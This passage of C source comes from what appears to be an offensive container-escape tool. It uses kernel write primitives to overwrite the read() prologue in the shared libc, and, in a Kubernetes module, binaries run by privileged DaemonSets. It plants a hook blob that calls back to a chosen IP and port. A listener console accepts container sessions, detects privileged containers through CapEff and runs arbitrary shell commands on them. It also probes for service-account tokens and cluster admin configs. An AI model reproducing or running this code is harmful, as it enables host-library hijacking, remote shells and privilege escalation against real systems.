
/* ANSI colour helpers (honour NO_COLOR) */
static const char *clr(const char *code)
{
    const char *nc = getenv("NO_COLOR");
    return (nc && *nc) ? "" : code;
}
#define C_RESET clr("\x1b[0m")
#define C_BOLD  clr("\x1b[1m")
#define C_GREEN clr("\x1b[32m")
#define C_RED   clr("\x1b[31m")
#define C_CYAN  clr("\x1b[36m")
#define C_YELLOW clr("\x1b[33m")

static int choose_backend(const char *want)
{
    if (want && strcmp(want, "dirtywrap") == 0) return dw_probe() == 0 ? BACKEND_DW : 0;
    if (want && strcmp(want, "afalg") == 0) return afalg_probe() == 0 ? BACKEND_AFALG : 0;
    if (want && strcmp(want, "dirtyfrag") == 0) return dirtyfrag_probe() == 0 ? BACKEND_DIRTYFRAG : 0;
    if (dw_probe() == 0) return BACKEND_DW;
    if (afalg_probe() == 0) return BACKEND_AFALG;
    if (dirtyfrag_probe() == 0) return BACKEND_DIRTYFRAG;
    return 0;
}

static int backend_write(int fd, off_t off, const uint8_t *data, size_t len)
{
    if (g_backend == BACKEND_DW) return dw_write(fd, off, data, len);
    if (g_backend == BACKEND_AFALG) return afalg_write(fd, off, data, len);
    if (g_backend == BACKEND_DIRTYFRAG) return dirtyfrag_write(fd, off, data, len);
    return -1;
}

static int backend_write_verify(int fd, off_t off, const uint8_t *data, size_t len, const char *label)
{
    if (backend_write(fd, off, data, len) < 0) {
        fprintf(stderr, "[-] %s: backend write failed: %s\n", label, strerror(errno));
        return -1;
    }
    uint8_t *chk = malloc(len);
    if (!chk) return -1;
    if (pread_full(fd, chk, len, off) < 0 || memcmp(chk, data, len) != 0) {
        fprintf(stderr, "[-] %s: verify failed after write\n", label);
        free(chk);
        return -1;
    }
    free(chk);
    if (verbose) fprintf(stderr, "[+] %s: wrote+verified %zu bytes at file+0x%llx\n",
                        label, len, (unsigned long long)off);
    return 0;
}

/* ------------------------------------------------------------------ */
/* Hook blob patching                                                  */
/* ------------------------------------------------------------------ */

static uint32_t find_u32_uniq(const uint8_t *b, size_t len, uint32_t v)
{
    uint8_t pat[4];
    memcpy(pat, &v, 4);
    for (size_t i = 0; i + 4 <= len; i++) {
        if (b[i] == pat[0] && b[i + 1] == pat[1] && b[i + 2] == pat[2] && b[i + 3] == pat[3])
            return (uint32_t)i;
    }
    return 0xFFFFFFFFu;
}

static uint32_t find_u16_uniq(const uint8_t *b, size_t len, uint16_t v)
{
    uint8_t pat[2];
    memcpy(pat, &v, 2);
    int cnt = 0;
    uint32_t pos = 0xFFFFFFFFu;
    for (size_t i = 0; i + 2 <= len; i++) {
        if (b[i] == pat[0] && b[i + 1] == pat[1]) { cnt++; pos = (uint32_t)i; }
    }
    return cnt == 1 ? pos : 0xFFFFFFFFu;
}

static int build_hook_blob(const struct layout *L, uint32_t ip_le, uint16_t port_be,
                           uint32_t gen, uint8_t *out, size_t outsz)
{
    if (hook_blob_len > outsz) return -1;
    memcpy(out, hook_blob, hook_blob_len);
    size_t len = hook_blob_len;

    uint32_t o_gcmp = find_u32_uniq(out, len, SEN_GATE_CMP);
    uint32_t o_gmov = find_u32_uniq(out, len, SEN_GATE_MOV);
    uint32_t o_fcmp = find_u32_uniq(out, len, SEN_FAST_CMP);
    uint32_t o_jmp = find_u32_uniq(out, len, SEN_JMP_READ);
    uint32_t o_ip = find_u32_uniq(out, len, SEN_IP);
    uint32_t o_port = find_u16_uniq(out, len, SEN_PORT);
    if (o_gcmp == 0xFFFFFFFFu || o_gmov == 0xFFFFFFFFu || o_fcmp == 0xFFFFFFFFu ||
        o_jmp == 0xFFFFFFFFu || o_ip == 0xFFFFFFFFu || o_port == 0xFFFFFFFFu) {
        fprintf(stderr, "[-] hook blob sentinel not found / not unique\n");
        return -1;
    }

    /* generation constants: two occurrences of SEN_GATE_GEN (cmp imm + mov imm) */
    uint32_t gen_offs[4];
    int ngen = 0;
    for (size_t i = 0; i + 4 <= len && ngen < 4; i++) {
        uint32_t v;
        memcpy(&v, out + i, 4);
        if (v == SEN_GATE_GEN) { gen_offs[ngen++] = (uint32_t)i; i += 3; }
    }
    if (ngen != 2) {
        fprintf(stderr, "[-] hook blob generation sentinel count=%d (want 2)\n", ngen);
        return -1;
    }
    memcpy(out + gen_offs[0], &gen, 4);
    memcpy(out + gen_offs[1], &gen, 4);

    /* gate cmp: 81 3d <disp32> <imm32> -> RIP = disp_off + 8 */
    int32_t d = (int32_t)(L->gate_va - (L->cave_va + o_gcmp + 8));
    memcpy(out + o_gcmp, &d, 4);
    /* gate mov: c7 05 <disp32> imm32 -> RIP = disp_off + 8 */
    d = (int32_t)(L->gate_va - (L->cave_va + o_gmov + 8));
    memcpy(out + o_gmov, &d, 4);

    /* fast path prologue emulation slot starts at o_fcmp - 2 (20 bytes) */
    uint32_t slot = o_fcmp - 2;
    if (slot + HOOK_EMU_SLOT > len) return -1;
    memset(out + slot, 0x90, HOOK_EMU_SLOT);
    switch (L->prologue_kind) {
    case PROLOGUE_OLD_CMPB: {
        out[slot] = 0x80; out[slot + 1] = 0x3d;
        d = (int32_t)(L->single_thr_va - (L->cave_va + slot + 7));
        memcpy(out + slot + 2, &d, 4);
        out[slot + 6] = 0x00;
        break;
    }
    case PROLOGUE_OLD_CMPL: {
        out[slot] = 0x83; out[slot + 1] = 0x3d;
        d = (int32_t)(L->single_thr_va - (L->cave_va + slot + 7));
        memcpy(out + slot + 2, &d, 4);
        out[slot + 6] = 0x00;
        break;
    }
    case PROLOGUE_OLD_MULTITHREAD: {
        out[slot] = 0x48; out[slot + 1] = 0x8d; out[slot + 2] = 0x05;
        d = (int32_t)(L->single_thr_va - (L->cave_va + slot + 7));
        memcpy(out + slot + 3, &d, 4);
        out[slot + 7] = 0x8b; out[slot + 8] = 0x00;
        out[slot + 9] = 0x85; out[slot + 10] = 0xc0;
        break;
    }
    case PROLOGUE_GLIBC243_PUSH_RBP: {
        static const uint8_t seq[7] = { 0x55, 0x48, 0x63, 0xff, 0x45, 0x31, 0xc9 };
        memcpy(out + slot, seq, 7);
        break;
    }
    case PROLOGUE_TLS_FS:
        memcpy(out + slot, L->tls_mov, 8);
        break;
    case PROLOGUE_GLIBC241_SUB: {
        static const uint8_t seq[17] = {
            0x48, 0x83, 0xec, 0x10, 0x48, 0x63, 0xff, 0x45, 0x31,
            0xc9, 0x45, 0x31, 0xc0, 0x6a, 0x00, 0x31, 0xc9
        };
        memcpy(out + slot, seq, 17);
        break;
    }
    case PROLOGUE_ARCH_FS:
        memcpy(out + slot, L->arch_emu, 27);
        break;
    default:
        return -1;
    }

    /* E9 <disp32> -> read() + hook_len ; RIP = disp_off + 4 */
    d = (int32_t)((L->read_va + (uint64_t)L->hook_len) - (L->cave_va + o_jmp + 4));
    memcpy(out + o_jmp, &d, 4);

    memcpy(out + o_ip, &ip_le, 4);
    memcpy(out + o_port, &port_be, 2);
    return 0;
}

/* ------------------------------------------------------------------ */
/* Backup / restore                                                    */
/* ------------------------------------------------------------------ */

static int save_backup(const char *path, const struct pcx_backup *b)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) { fprintf(stderr, "[-] open backup %s: %s\n", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, b, sizeof(*b));
    close(fd);
    if (n != (ssize_t)sizeof(*b)) { fprintf(stderr, "[-] write backup failed\n"); return -1; }
    return 0;
}

static int load_backup(const char *path, struct pcx_backup *b)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, b, sizeof(*b));
    close(fd);
    if (n != (ssize_t)sizeof(*b)) return -1;
    if (b->magic != PCX_MAGIC || b->version != PCX_VERSION) return -1;
    return 0;
}

static int do_restore(const char *libc_override, const char *want_backend, int force)
{
    struct pcx_backup b;
    if (load_backup(g_backup_path, &b) < 0) {
        fprintf(stderr, "[-] no valid backup at %s\n", g_backup_path);
        return -1;
    }
    const char *libc = libc_override && *libc_override ? libc_override : b.libc_path;
    snprintf(g_write_path, sizeof(g_write_path), "%s", libc);
    int fd = open(libc, O_RDONLY);
    if (fd < 0) { fprintf(stderr, "[-] open %s: %s\n", libc, strerror(errno)); return -1; }

    /* verify build-id if present */
    if (b.build_id_len > 0) {
        Elf64_Ehdr eh;
        uint8_t cur[32]; int curlen = 0;
        if (pread_full(fd, &eh, sizeof(eh), 0) == 0) {
            read_build_id(fd, &eh, cur, &curlen);
            if (curlen != (int)b.build_id_len || memcmp(cur, b.build_id, curlen) != 0) {
                fprintf(stderr, "[-] libc build-id mismatch (backup is for a different libc)\n");
                close(fd);
                return -1;
            }
        }
    }

    g_backend = choose_backend(want_backend);
    if (!g_backend) { fprintf(stderr, "[-] no write backend available for restore\n"); close(fd); return -1; }

    uint8_t curp[32];
    if (pread_full(fd, curp, sizeof(curp), (off_t)b.read_foff) < 0) { close(fd); return -1; }
    if (memcmp(curp, b.orig_prologue, b.hook_len) == 0) {
        fprintf(stderr, "[*] read() prologue already matches the backup (already restored); removing stale backup\n");
        close(fd);
        unlink(g_backup_path);
        return 0;
    }
    if (curp[0] != 0xE9 && !force) {
        fprintf(stderr, "[-] read() prologue does not look like our hook; use --force to override\n");
        close(fd);
        return -1;
    }

    if (backend_write_verify(fd, (off_t)b.read_foff, b.orig_prologue, b.hook_len,
                             "restore read() prologue") < 0) {
        close(fd);
        return -1;
    }
    if (b.blob_len > 0) {
        uint8_t *zeros = calloc(1, b.blob_len);
        if (!zeros) { close(fd); return -1; }
        if (backend_write_verify(fd, (off_t)b.cave_foff, zeros, b.blob_len, "zero text cave") < 0) {
            free(zeros);
            close(fd);
            return -1;
        }
        free(zeros);
    }
    close(fd);
    unlink(g_backup_path);
    if (verbose) fprintf(stderr, "[+] restore complete; backup removed\n");
    return 0;
}

/* Disaster recovery when the backup file was lost: reconstruct the backup
 * facts (original prologue, offsets, build-id) from a clean copy of the same
 * libc fetched from anywhere (e.g. host /tmp or another container). */
static int restore_from_clean(const char *clean_path, const char *live_libc,
                              const char *want_backend)
{
    struct layout C;
    if (discover_layout(clean_path, &C) < 0) {
        fprintf(stderr, "[-] clean libc %s is not usable as reference\n", clean_path);
        return -1;
    }
    struct pcx_backup b;
    memset(&b, 0, sizeof(b));
    b.magic = PCX_MAGIC;
    b.version = PCX_VERSION;
    snprintf(b.libc_path, sizeof(b.libc_path), "%s", live_libc);
    b.read_foff = C.read_foff;
    b.read_va = C.read_va;
    b.cave_foff = C.cave_foff;
    b.cave_va = C.cave_va;
    b.gate_va = C.gate_va;
    b.hook_len = (uint32_t)C.hook_len;
    b.prologue_kind = (uint32_t)C.prologue_kind;
    b.blob_len = (uint32_t)hook_blob_len;
    if (pread_full(C.fd, b.orig_prologue, sizeof(b.orig_prologue), (off_t)C.read_foff) < 0) {
        close(C.fd);
        return -1;
    }
    b.build_id_len = (uint32_t)C.build_id_len;
    memcpy(b.build_id, C.build_id, C.build_id_len);
    close(C.fd);

    if (save_backup(g_backup_path, &b) < 0)
        return -1;
    if (verbose) fprintf(stderr, "[*] rebuilt backup from clean libc %s -> %s\n",
                        clean_path, g_backup_path);
    return do_restore(live_libc, want_backend, 1);
}

/* ------------------------------------------------------------------ */
/* Manager / console                                                   */
/* ------------------------------------------------------------------ */

/* ------------------------------------------------------------------ */
/* Kubernetes module: patch binaries executed by privileged DaemonSets */
/* ------------------------------------------------------------------ */

#define K8S_BACKUP_PATH "/tmp/pcx_k8s_backup.bin"
#define K8S_BACKUP_MAGIC 0x4B385843u /* "CX8K" */
#define K8S_MAX_TARGETS 16

struct k8s_entry {
    char path[PATH_MAX];
    uint64_t off;
    uint32_t len;
    uint32_t reserved;
    uint8_t orig[256];
};

struct k8s_backup {
    uint32_t magic;
    uint32_t version;
    uint32_t count;
    uint32_t reserved;
    struct k8s_entry e[K8S_MAX_TARGETS];
};

static const char *const k8s_default_targets[] = {
    "/usr/sbin/ipset", "/sbin/ipset",
    "/usr/sbin/nft", "/sbin/nft",
    "/usr/sbin/xtables-legacy-multi", "/sbin/xtables-legacy-multi",
    "/usr/sbin/xtables-nft-multi", "/sbin/xtables-nft-multi",
    NULL
};

static int do_k8s_restore(const char *backend_opt)
{
    struct k8s_backup kb;
    int fd = open(K8S_BACKUP_PATH, O_RDONLY);
    if (fd < 0) {
        fprintf(stderr, "[-] no k8s backup at %s\n", K8S_BACKUP_PATH);
        return -1;
    }
    ssize_t n = read(fd, &kb, sizeof(kb));
    close(fd);
    if (n != (ssize_t)sizeof(kb) || kb.magic != K8S_BACKUP_MAGIC || kb.version != 1 ||
        kb.count > K8S_MAX_TARGETS) {
        fprintf(stderr, "[-] invalid k8s backup\n");
        return -1;
    }
    g_backend = choose_backend(backend_opt);
    if (!g_backend) {
        fprintf(stderr, "[-] no write backend available for k8s restore\n");
        return -1;
    }
    int ok = 0;
    for (uint32_t i = 0; i < kb.count; i++) {
        struct k8s_entry *e = &kb.e[i];
        int tfd = open(e->path, O_RDONLY);
        if (tfd < 0) {
            fprintf(stderr, "[-] k8s restore open %s: %s\n", e->path, strerror(errno));
            continue;
        }
        uint8_t cur[256];
        if (e->len <= sizeof(cur) && pread_full(tfd, cur, e->len, (off_t)e->off) == 0 &&
            memcmp(cur, e->orig, e->len) == 0) {
            close(tfd);
            ok++;
            continue;
        }
        snprintf(g_write_path, sizeof(g_write_path), "%s", e->path);
        if (backend_write_verify(tfd, (off_t)e->off, e->orig, e->len, "k8s restore") == 0)
            ok++;
        close(tfd);
    }
    if (ok == (int)kb.count) {
        unlink(K8S_BACKUP_PATH);
        if (verbose) fprintf(stderr, "[+] k8s targets restored (%d/%u); backup removed\n", ok, kb.count);
        return 0;
    }
    fprintf(stderr, "[-] k8s restore incomplete (%d/%u)\n", ok, kb.count);
    return -1;
}

struct sess {
    int fd;
    char label[80];
    char ip[32];
    int uid;
    unsigned long long capeff;
    int privileged;
    char lbuf[512];
    size_t llen;
};

static struct sess g_sess[PCX_MAX_SESS];
static int g_nsess = 0;
static int g_target = -1;

static int capeff_is_privileged(unsigned long long cap)
{
    /* capabilities beyond Docker's default set: SYS_ADMIN, NET_ADMIN,
       SYS_PTRACE, SYS_MODULE, SYS_RAWIO, DAC_READ_SEARCH */
    const unsigned long long mask = (1ULL << 21) | (1ULL << 12) | (1ULL << 19) |
                                    (1ULL << 16) | (1ULL << 17) | (1ULL << 2);
    return (cap & mask) != 0;
}

static void log_session_list(void)
{
    fprintf(stderr, "[*] sessions: %d\n", g_nsess);
    for (int i = 0; i < g_nsess; i++) {
        struct sess *s = &g_sess[i];
        const char *tgt = i == g_target ? "*" : " ";
        if (s->privileged) {
            fprintf(stderr, "   [%d]%s %s%s%s (%s) uid=%d %s[PRIVILEGED]%s\n", i + 1, tgt,
                    C_BOLD, s->label, C_RESET, s->ip, s->uid, C_RED, C_RESET);
        } else {
            fprintf(stderr, "   [%d]%s %s (%s) uid=%d\n", i + 1, tgt, s->label, s->ip, s->uid);
        }
    }
}

/* Feed session output through a per-session line buffer. Internal probe
 * lines (UID=/GID=/CAPEFF=) are consumed to detect privileged containers. */
static void sess_feed(struct sess *s, const char *data, size_t n)
{
    for (size_t i = 0; i < n; i++) {
        char c = data[i];
        if (s->llen < sizeof(s->lbuf) - 1)
            s->lbuf[s->llen++] = c;
        if (c == '\n' || s->llen >= sizeof(s->lbuf) - 1) {
            s->lbuf[s->llen] = 0;
            size_t l = s->llen;
            while (l && (s->lbuf[l - 1] == '\n' || s->lbuf[l - 1] == '\r'))
                s->lbuf[--l] = 0;
            if (strncmp(s->lbuf, "UID=", 4) == 0) {
                s->uid = atoi(s->lbuf + 4);
            } else if (strncmp(s->lbuf, "GID=", 4) == 0) {
                /* ignore */
            } else if (strncmp(s->lbuf, "CAPEFF=", 7) == 0) {
                s->capeff = strtoull(s->lbuf + 7, NULL, 16);
                s->privileged = capeff_is_privileged(s->capeff);
                if (s->privileged) {
                    fprintf(stderr, "%s%s[%s] *** PRIVILEGED CONTAINER *** uid=%d CapEff=0x%llx%s\n",
                            C_BOLD, C_RED, s->label, s->uid, s->capeff, C_RESET);
                } else {
                    fprintf(stderr, "[%s] uid=%d CapEff=0x%llx (not privileged)\n",
                            s->label, s->uid, s->capeff);
                }
            } else if (s->lbuf[0]) {
                fprintf(stderr, "[%s] %s\n", s->label, s->lbuf);
            }
            s->llen = 0;
        }
    }
}

static void send_to_targets(const char *cmd)
{
    char line[1024];
    snprintf(line, sizeof(line), "%s\n", cmd);
    if (g_target >= 0 && g_target < g_nsess) {
        (void)send(g_sess[g_target].fd, line, strlen(line), MSG_NOSIGNAL);
        fprintf(stderr, "[*] -> [%d] %s\n", g_target + 1, cmd);
    } else {
        for (int i = 0; i < g_nsess; i++)
            (void)send(g_sess[i].fd, line, strlen(line), MSG_NOSIGNAL);
        fprintf(stderr, "[*] -> all (%d): %s\n", g_nsess, cmd);
    }
}

static void handle_console_line(char *line, const char *libc_opt, const char *backend_opt, int *do_quit)
{
    while (*line == ' ' || *line == '\t') line++;
    size_t len = strlen(line);
    while (len && (line[len - 1] == '\r' || line[len - 1] == ' ' || line[len - 1] == '\t'))
        line[--len] = 0;
    if (!*line)
        return;

    if (strcmp(line, "list") == 0) {
        log_session_list();
    } else if (strncmp(line, "target", 6) == 0 && (line[6] == ' ' || line[6] == '\t' || line[6] == 0)) {
        char *arg = line + 6;
        while (*arg == ' ' || *arg == '\t') arg++;
        if (strncmp(arg, "all", 3) == 0 || !*arg) {
            g_target = -1;
            fprintf(stderr, "[*] target=all\n");
        } else {
            int idx = atoi(arg) - 1;
            if (idx >= 0 && idx < g_nsess) {
                g_target = idx;
                fprintf(stderr, "[*] target=[%d] %s\n", idx + 1, g_sess[idx].label);
            } else {
                fprintf(stderr, "[-] no such session\n");
            }
        }
    } else if (strncmp(line, "exec ", 5) == 0) {
        char *cmd = line + 5;
        while (*cmd == ' ' || *cmd == '\t') cmd++;
        if (*cmd) send_to_targets(cmd);
        else fprintf(stderr, "usage: exec <cmd>\n");
    } else if (strcmp(line, "unhook") == 0) {
        if (g_hook_active && do_restore(libc_opt, backend_opt, 0) == 0) {
            g_hook_active = 0;
            fprintf(stderr, "[*] unhook done: read() prologue restored, cave zeroed\n");
        }
        if (g_k8s_active && do_k8s_restore(backend_opt) == 0) {
            g_k8s_active = 0;
            fprintf(stderr, "[*] unhook done: k8s targets restored\n");
        }
    } else if (strcmp(line, "quit") == 0 || strcmp(line, "exit") == 0) {
        *do_quit = 1;
    } else if (strcmp(line, "help") == 0 || strcmp(line, "?") == 0) {
        fprintf(stderr,
                "commands:\n"
                "  list                  list connected containers\n"
                "  target <n|all>        select session / all sessions\n"
                "  exec <cmd>            run a shell command on target\n"
                "  unhook                restore read() prologue, zero cave\n"
                "  quit                  exit\n");
    } else {
        fprintf(stderr, "[-] unknown command: %s (try: help)\n", line);
    }
}

static int g_prompt_shown = 0;

static void on_stop_signal(int sig)
{
    (void)sig;
    g_stop = 1;
}

/* Async session output must not be glued onto the end of "pcx> " */
static void prompt_interrupt(void)
{
    if (g_prompt_shown) {
        fputc('\n', stderr);
        fflush(stderr);
        g_prompt_shown = 0;
    }
}

static int run_manager(int lfd, int max_sess, const char *libc_opt, const char *backend_opt)
{
    int watch_stdin = 1;
    char inbuf[8192];
    size_t inlen = 0;
    int need_prompt = 1;
    int do_quit = 0;
    while (!do_quit) {
        int want_prompt = watch_stdin && need_prompt && !g_prompt_shown;
        fd_set rfds;
        FD_ZERO(&rfds);
        FD_SET(lfd, &rfds);
        int maxfd = lfd;
        if (watch_stdin) { FD_SET(0, &rfds); if (maxfd < 0) maxfd = 0; }
        for (int i = 0; i < g_nsess; i++) {
            FD_SET(g_sess[i].fd, &rfds);
            if (g_sess[i].fd > maxfd) maxfd = g_sess[i].fd;
        }
        /* After async output, wait a short quiet period before drawing the
           prompt so lines do not get interleaved with repeated prompts. */
        struct timeval tv = { 0, 50000 };
        int r = select(maxfd + 1, &rfds, NULL, NULL, want_prompt ? &tv : NULL);
        if (r < 0) {
            if (errno == EINTR) {
                if (g_stop) break;
                continue;
            }
            perror("select");
            break;
        }
        if (r == 0) {
            if (want_prompt) {
                fprintf(stderr, "pcx> ");
                fflush(stderr);
                g_prompt_shown = 1;
                need_prompt = 0;
            }
            continue;
        }

        for (int i = 0; i < g_nsess; i++) {
            if (FD_ISSET(g_sess[i].fd, &rfds)) {
                char buf[2048];
                ssize_t n = recv(g_sess[i].fd, buf, sizeof(buf) - 1, 0);
                prompt_interrupt();
                if (n <= 0) {
                    fprintf(stderr, "[*] session closed: %s\n", g_sess[i].label);
                    close(g_sess[i].fd);
                    g_sess[i] = g_sess[--g_nsess];
                    if (g_target >= g_nsess) g_target = -1;
                    need_prompt = 1;
                    i--;
                    continue;
                }
                buf[n] = 0;
                sess_feed(&g_sess[i], buf, (size_t)n);
                need_prompt = 1;
            }
        }

        if (FD_ISSET(lfd, &rfds)) {
            struct sockaddr_in peer;
            socklen_t pl = sizeof(peer);
            int fd = accept(lfd, (struct sockaddr *)&peer, &pl);
            if (fd < 0) continue;
            prompt_interrupt();
            need_prompt = 1;
            struct timeval tv = { 3, 0 };
            setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
            char label[65];
            memset(label, 0, sizeof(label));
            ssize_t n = recv(fd, label, 65, MSG_WAITALL);
            if (n <= 0) { close(fd); continue; }
            label[64] = 0;
            char ip[32];
            inet_ntop(AF_INET, &peer.sin_addr, ip, sizeof(ip));
            int dup = 0;
            for (int j = 0; j < g_nsess; j++)
                if (strcmp(g_sess[j].label, label) == 0) { dup = 1; break; }
            if (dup) {
                fprintf(stderr, "[mgr] REJECT duplicate container=%s peer=%s -> closing\n", label, ip);
                close(fd);
                continue;
            }
            if (g_nsess >= max_sess) {
                fprintf(stderr, "[mgr] REJECT container=%s peer=%s (capacity %d full) -> closing\n",
                        label, ip, max_sess);
                close(fd);
                continue;
            }
            memset(&g_sess[g_nsess], 0, sizeof(g_sess[g_nsess]));
            g_sess[g_nsess].fd = fd;
            g_sess[g_nsess].uid = -1;
            snprintf(g_sess[g_nsess].label, sizeof(g_sess[g_nsess].label), "%s", label);
            snprintf(g_sess[g_nsess].ip, sizeof(g_sess[g_nsess].ip), "%s", ip);
            g_nsess++;
            fprintf(stderr, "[mgr] SESSION %d accepted container=%s peer=%s (active=%d/%d)\n",
                    g_nsess, label, ip, g_nsess, max_sess);
            const char *probe =
                "echo PCX_READY; "
                "id 2>/dev/null || /bin/busybox id 2>/dev/null; "
                "while read k v r; do case \"$k\" in "
                "\"Uid:\") echo UID=$v;; \"Gid:\") echo GID=$v;; "
                "\"CapEff:\") echo CAPEFF=$v;; esac; done < /proc/self/status; "
                "hostname 2>/dev/null || /bin/busybox hostname 2>/dev/null\n";
            (void)send(fd, probe, strlen(probe), MSG_NOSIGNAL);
        }

        if (watch_stdin && FD_ISSET(0, &rfds)) {
            if (inlen >= sizeof(inbuf) - 1)
                inlen = 0;
            ssize_t n = read(0, inbuf + inlen, sizeof(inbuf) - 1 - inlen);
            if (n <= 0) {
                watch_stdin = 0;
            } else {
                g_prompt_shown = 0; /* terminal echoed the newline (or pipe input) */
                inlen += (size_t)n;
                inbuf[inlen] = 0;
                char *p = inbuf;
                char *end = inbuf + inlen;
                while (p < end && !do_quit) {
                    char *nl = memchr(p, '\n', (size_t)(end - p));
                    if (!nl) break;
                    *nl = 0;
                    handle_console_line(p, libc_opt, backend_opt, &do_quit);
                    p = nl + 1;
                }
                if (!do_quit) {
                    size_t rem = inlen - (size_t)(p - inbuf);
                    memmove(inbuf, p, rem);
                    inlen = rem;
                    if (inlen >= sizeof(inbuf) - 1)
                        inlen = 0;
                    need_prompt = 1;
                }
            }
        }
    }
    /* quit/exit/EOF/Ctrl+C: always try to put the shared libc back */
    if (g_hook_active) {
        signal(SIGINT, SIG_IGN);
        signal(SIGTERM, SIG_IGN);
        fprintf(stderr, "[*] auto-restore before exit...\n");
        if (do_restore(libc_opt, backend_opt, 0) == 0) {
            g_hook_active = 0;
            fprintf(stderr, "[*] hook removed; libc restored\n");
        } else {
            fprintf(stderr, "[-] auto-restore failed; run 'pcx restore' (or 'pcx restore --clean <clean-libc>')\n");
        }
    }
    if (g_k8s_active) {
        signal(SIGINT, SIG_IGN);
        signal(SIGTERM, SIG_IGN);
        fprintf(stderr, "[*] restoring k8s targets before exit...\n");
        if (do_k8s_restore(backend_opt) == 0) {
            g_k8s_active = 0;
            fprintf(stderr, "[*] k8s targets restored\n");
        } else {
            fprintf(stderr, "[-] k8s auto-restore failed; run 'pcx k8s --restore'\n");
        }
    }
    for (int i = 0; i < g_nsess; i++) close(g_sess[i].fd);
    close(lfd);
    return 0;
}

/* ------------------------------------------------------------------ */
/* libc resolution / local IP                                          */
/* ------------------------------------------------------------------ */

static const char *const libc_candidates[] = {
    "/usr/lib/x86_64-linux-gnu/libc.so.6",
    "/lib/x86_64-linux-gnu/libc.so.6",
    "/usr/lib64/libc.so.6",
    "/lib64/libc.so.6",
    "/usr/lib/libc.so.6",
    "/lib/libc.so.6",
    NULL,
};

static int resolve_libc(const char *given, char *out, size_t outsz)
{
    if (given && *given) {
        if (access(given, R_OK) != 0) { fprintf(stderr, "[-] libc not readable: %s\n", given); return -1; }
        snprintf(out, outsz, "%s", given);
        return 0;
    }
    for (int i = 0; libc_candidates[i]; i++) {
        if (access(libc_candidates[i], R_OK) == 0) {
            snprintf(out, outsz, "%s", libc_candidates[i]);
            return 0;
        }
    }
    fprintf(stderr, "[-] could not find libc.so.6 (use --libc PATH)\n");
    return -1;
}

static int local_ipv4(char *out, size_t outsz)
{
    struct ifaddrs *ifa = NULL;
    char fallback[INET_ADDRSTRLEN] = "";
    if (getifaddrs(&ifa) == 0) {
        for (struct ifaddrs *i = ifa; i; i = i->ifa_next) {
            if (!i->ifa_addr || i->ifa_addr->sa_family != AF_INET)
                continue;
            if (!(i->ifa_flags & IFF_UP))
                continue;
            struct sockaddr_in *sin = (struct sockaddr_in *)i->ifa_addr;
            if (sin->sin_addr.s_addr == htonl(INADDR_LOOPBACK))
                continue;
            char ip[INET_ADDRSTRLEN];
            if (!inet_ntop(AF_INET, &sin->sin_addr, ip, sizeof(ip)))
                continue;
            if (i->ifa_name && (strncmp(i->ifa_name, "eth", 3) == 0 ||
                                strncmp(i->ifa_name, "ens", 3) == 0 ||
                                strncmp(i->ifa_name, "enp", 3) == 0 ||
                                strncmp(i->ifa_name, "wlan", 4) == 0)) {
                snprintf(out, outsz, "%s", ip);
                freeifaddrs(ifa);
                return 0;
            }
            if (!fallback[0])
                snprintf(fallback, sizeof(fallback), "%s", ip);
        }
        freeifaddrs(ifa);
        if (fallback[0]) {
            snprintf(out, outsz, "%s", fallback);
            return 0;
        }
    }
    /* ioctl fallback */
    struct ifreq ifr;
    const char *names[] = { "eth0", "ens3", "enp0s3", "wlan0", NULL };
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) return -1;
    for (int i = 0; names[i]; i++) {
        memset(&ifr, 0, sizeof(ifr));
        snprintf(ifr.ifr_name, sizeof(ifr.ifr_name), "%s", names[i]);
        if (ioctl(s, SIOCGIFADDR, &ifr) == 0) {
            struct sockaddr_in *sin = (struct sockaddr_in *)&ifr.ifr_addr;
            if (inet_ntop(AF_INET, &sin->sin_addr, out, (socklen_t)outsz)) { close(s); return 0; }
        }
    }
    close(s);
    return -1;
}

static uint32_t ip_to_le(const char *ip)
{
    uint8_t o[4];
    if (sscanf(ip, "%hhu.%hhu.%hhu.%hhu", &o[0], &o[1], &o[2], &o[3]) != 4) return 0;
    return (uint32_t)o[0] | ((uint32_t)o[1] << 8) | ((uint32_t)o[2] << 16) | ((uint32_t)o[3] << 24);
}

static uint16_t port_to_be(int port)
{
    return (uint16_t)(((port >> 8) & 0xff) | ((port & 0xff) << 8));
}

/* ------------------------------------------------------------------ */
/* Commands                                                            */
/* ------------------------------------------------------------------ */

static void print_k8s_targets(void)
{
    printf("k8s daemonset targets: ");
    int cnt = 0;
    for (int i = 0; k8s_default_targets[i]; i++) {
        if (access(k8s_default_targets[i], R_OK) == 0) {
            printf("%s%s", cnt ? ", " : "", k8s_default_targets[i]);
            cnt++;
        }
    }
    if (!cnt) printf("none (ipset/nft/xtables-* not found)");
    printf("\n");
}

static void probe_environment(void)
{
    int sa = (access("/var/run/secrets/kubernetes.io/serviceaccount/token", R_OK) == 0);
    const char *kh = getenv("KUBERNETES_SERVICE_HOST");
    const char *kp = getenv("KUBERNETES_SERVICE_PORT");
    if (sa || (kh && *kh)) {
        char ns[64] = "";
        FILE *f = fopen("/var/run/secrets/kubernetes.io/serviceaccount/namespace", "r");
        if (f) {
            if (fgets(ns, sizeof(ns), f)) {
                char *nl = strchr(ns, '\n');
                if (nl) *nl = 0;
            }
            fclose(f);
        }
        printf("environment          : %s[POD]%s kubernetes pod", C_BOLD, C_RESET);
        if (ns[0]) printf(" (namespace=%s)", ns);
        if (sa) printf(" serviceaccount=present");
        if (kh && *kh) printf(" apiserver=%s:%s", kh, kp ? kp : "?");
        printf("\n");
        print_k8s_targets();
        printf("k8s hint             : pcx k8s --backend dirtywrap   (lhost/lport auto-detected)\n");
        return;
    }
    /* node-level detection (running on a Kubernetes node rather than inside a pod) */
    int kubelet = (access("/usr/bin/kubelet", X_OK) == 0 || access("/usr/local/bin/kubelet", X_OK) == 0);
    int kconf = (access("/etc/kubernetes/kubelet.conf", R_OK) == 0);
    int kvar = (access("/var/lib/kubelet/config.yaml", R_OK) == 0);
    int kman = (access("/etc/kubernetes/manifests", F_OK) == 0);
    int kadmin = (access("/etc/kubernetes/admin.conf", R_OK) == 0);
    if (kubelet || kconf || kvar || kman || kadmin) {
        printf("environment          : %s%s[NODE]%s kubernetes node%s [", C_BOLD, C_YELLOW, C_RESET,
